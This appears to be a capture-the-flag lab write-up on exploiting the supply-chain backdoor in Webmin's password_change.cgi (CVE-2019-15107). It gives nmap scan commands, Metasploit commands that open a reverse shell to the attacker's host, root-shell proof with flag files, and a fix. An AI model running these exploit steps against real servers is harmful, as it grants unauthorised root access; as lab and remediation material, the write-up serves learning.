Webmin - CVE-2019-15107
Target
Service: Webmin 1.890 - 1.920
Port: 10000/tcp
CVE: CVE-2019-15107
Scanning
nmap -sV -Pn -n -sT <target-ip>
Found:

10000/tcp open http  MiniServ 1.890 (Webmin httpd)
Enumeration
Webmin version is vulnerable to backdoor in password_change.cgi
Backdoor was added via supply chain attack, not a normal coding bug
Reference: http://www.webmin.com/exploit.html
Webmin was informed: 17th August 2019
Metasploit module added in PR: 12219
File:

/usr/share/webmin/password_change.cgi
Exploitation
use exploit/linux/http/webmin_backdoor
set RHOSTS <target-ip>
set RPORT 10000
set LHOST <tun1-ip>
set LPORT 4444
exploit
Proof
sessions -i 1
shell
whoami
root
id
uid=0(root) gid=0(root) groups=0(root)
User flag:

cat /home/*/user.txt
user flag: THM{SUPPLY_CHAIN_COMPROMISE}

cat /root/root.txt
root flag : THM{UPDATE_YOUR_INSTALL}

Risk
Unauthenticated remote attacker can execute commands as root via backdoored password_change.cgi. No login required. Webmin runs as root, so RCE = full root compromise.

Fix
Update to Webmin 1.930 or later.

